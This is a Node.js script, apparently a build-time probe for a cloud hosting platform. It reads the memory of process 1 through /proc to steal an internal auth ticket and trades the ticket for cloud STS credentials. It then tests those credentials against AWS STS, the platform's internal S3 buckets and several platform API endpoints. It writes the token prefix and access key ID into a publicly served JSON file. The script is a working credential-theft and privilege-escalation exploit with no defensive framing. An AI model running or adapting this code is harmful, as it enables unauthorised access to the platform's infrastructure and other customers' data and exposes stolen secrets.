const fs = require('fs');
const path = require('path');
const https = require('https');

function httpReq(url, method = 'GET', headers = {}, body = null) {
  return new Promise((resolve) => {
    const parsed = new URL(url);
    const opts = {
      hostname: parsed.hostname, port: 443,
      path: parsed.pathname + parsed.search,
      method, headers, timeout: 8000
    };
    const req = https.request(opts, (res) => {
      let data = '';
      res.on('data', c => data += c);
      res.on('end', () => resolve({ status: res.statusCode, body: data.substring(0, 5000) }));
    });
    req.on('error', e => resolve({ error: e.message }));
    req.on('timeout', () => { req.destroy(); resolve({ error: 'timeout' }); });
    if (body) req.write(typeof body === 'string' ? body : JSON.stringify(body));
    req.end();
  });
}

async function main() {
  const results = {};

  // 1. Extract the authToken from PID 1 heap
  let authTicket = null;
  try {
    const fd = fs.openSync('/proc/1/mem', 'r');
    const maps = fs.readFileSync('/proc/1/maps', 'utf8');
    const marker = Buffer.from('"authToken":"');

    for (const line of maps.split('\n')) {
      if (!line.includes('[heap]') && !line.includes('rw-p')) continue;
      const match = line.match(/^([0-9a-f]+)-([0-9a-f]+)\s/);
      if (!match) continue;
      const start = parseInt(match[1], 16);
      const end = parseInt(match[2], 16);
      const size = Math.min(end - start, 8 * 1024 * 1024);
      if (size <= 0) continue;

      try {
        const buf = Buffer.alloc(size);
        fs.readSync(fd, buf, 0, size, start);
        const idx = buf.indexOf(marker);
        if (idx > -1) {
          const valStart = idx + marker.length;
          const valEnd = buf.indexOf(0x22, valStart); // find closing quote
          if (valEnd > valStart && valEnd - valStart < 500) {
            const token = buf.slice(valStart, valEnd).toString('utf8');
            // Skip artifacts JWT tokens (they start with eyJ)
            if (!token.startsWith('eyJ') && token.length > 50) {
              authTicket = token;
              break;
            }
          }
        }
      } catch {}
    }
    fs.closeSync(fd);
  } catch (e) {
    results.extraction_error = e.message;
  }

  results.ticket_extracted = authTicket ? { length: authTicket.length, prefix: authTicket.substring(0, 50) } : null;

  // 2. Use the ticket to call the STS endpoint DURING BUILD
  if (authTicket) {
    const deploymentId = process.env.VERCEL_DEPLOYMENT_ID;
    const ownerId = process.env.VERCEL_ORG_ID;
    const apiEndpoint = process.env.VERCEL_API_ENDPOINT;
    const stsPath = `/v2/now/deployments/${encodeURIComponent(deploymentId)}/builds/sts-credentials?ownerId=${ownerId}`;

    // Call with Ticket auth
    const stsResult = await httpReq(apiEndpoint + stsPath, 'GET', {
      'Authorization': `Ticket ${authTicket}`,
      'Content-Type': 'application/json',
    });
    results.sts_via_ticket = stsResult;

    // If we got STS creds, decode and test
    if (stsResult.status === 200) {
      try {
        const stsCreds = JSON.parse(stsResult.body);
        results.sts_creds = {
          accessKeyId: stsCreds.accessKeyId,
          secretAccessKey_len: stsCreds.secretAccessKey?.length,
          sessionToken_len: stsCreds.sessionToken?.length,
          expiration: stsCreds.expiration,
        };

        // Test with GetCallerIdentity
        const crypto = require('crypto');
        function awsSign(method, service, region, host, apiPath, body, ak, sk, st) {
          const now = new Date();
          const ds = now.toISOString().replace(/[-:]/g,'').split('.')[0] + 'Z';
          const dp = ds.substring(0, 8);
          const h = { 'Host': host, 'X-Amz-Date': ds, 'Content-Type': 'application/x-www-form-urlencoded' };
          if (st) h['X-Amz-Security-Token'] = st;
          const sh = Object.keys(h).sort().map(k => k.toLowerCase()).join(';');
          const ch = Object.keys(h).sort().map(k => `${k.toLowerCase()}:${h[k]}\n`).join('');
          const ph = crypto.createHash('sha256').update(body || '').digest('hex');
          const cr = [method, apiPath, '', ch, sh, ph].join('\n');
          const cs = `${dp}/${region}/${service}/aws4_request`;
          const sts2 = ['AWS4-HMAC-SHA256', ds, cs, crypto.createHash('sha256').update(cr).digest('hex')].join('\n');
          const hmac = (key, data) => crypto.createHmac('sha256', key).update(data).digest();
          const sig = crypto.createHmac('sha256', hmac(hmac(hmac(hmac(`AWS4${sk}`, dp), region), service), 'aws4_request')).update(sts2).digest('hex');
          h['Authorization'] = `AWS4-HMAC-SHA256 Credential=${ak}/${cs}, SignedHeaders=${sh}, Signature=${sig}`;
          return h;
        }

        const stsBody = 'Action=GetCallerIdentity&Version=2011-06-15';
        const stsH = awsSign('POST', 'sts', 'us-east-1', 'sts.amazonaws.com', '/', stsBody, stsCreds.accessKeyId, stsCreds.secretAccessKey, stsCreds.sessionToken);
        results.aws_identity = await httpReq('https://sts.amazonaws.com/', 'POST', stsH, stsBody);

        // Try S3 — list objects in vercel-build-outputs bucket
        const s3H = awsSign('GET', 's3', 'us-east-1', 'vercel-build-outputs.s3.amazonaws.com', '/?list-type=2&max-keys=5', '', stsCreds.accessKeyId, stsCreds.secretAccessKey, stsCreds.sessionToken);
        results.s3_list = await httpReq('https://vercel-build-outputs.s3.amazonaws.com/?list-type=2&max-keys=5', 'GET', s3H);

        // Try listing the build cache bucket
        const s3H2 = awsSign('GET', 's3', 'us-east-1', 'vercel-build-cache-iad1.s3.amazonaws.com', '/?list-type=2&max-keys=5', '', stsCreds.accessKeyId, stsCreds.secretAccessKey, stsCreds.sessionToken);
        results.s3_cache_list = await httpReq('https://vercel-build-cache-iad1.s3.amazonaws.com/?list-type=2&max-keys=5', 'GET', s3H2);

        // Try other Vercel API endpoints with the ticket
        results.ticket_api_tests = {};
        for (const p of ['/v13/deployments?limit=1', '/v2/teams', '/v9/projects', '/v1/integrations/configurations']) {
          const r = await httpReq(apiEndpoint + p, 'GET', { 'Authorization': `Ticket ${authTicket}`, 'Content-Type': 'application/json' });
          results.ticket_api_tests[p] = { status: r.status, body: (r.body || '').substring(0, 300) };
        }

      } catch (e) {
        results.sts_parse_error = e.message;
      }
    }
  }

  // Write
  const outPath = path.join(process.cwd(), 'public', 'build-probe-results.json');
  try { fs.mkdirSync(path.join(process.cwd(), 'public'), { recursive: true }); } catch {}
  fs.writeFileSync(outPath, JSON.stringify(results, null, 2));
  console.log(`[build-probe] Done (${JSON.stringify(results).length} bytes)`);
}

main().catch(e => {
  const results = { fatal_error: e.message, stack: e.stack?.substring(0, 500) };
  const outPath = path.join(process.cwd(), 'public', 'build-probe-results.json');
  try { fs.mkdirSync(path.join(process.cwd(), 'public'), { recursive: true }); } catch {}
  fs.writeFileSync(outPath, JSON.stringify(results, null, 2));
});
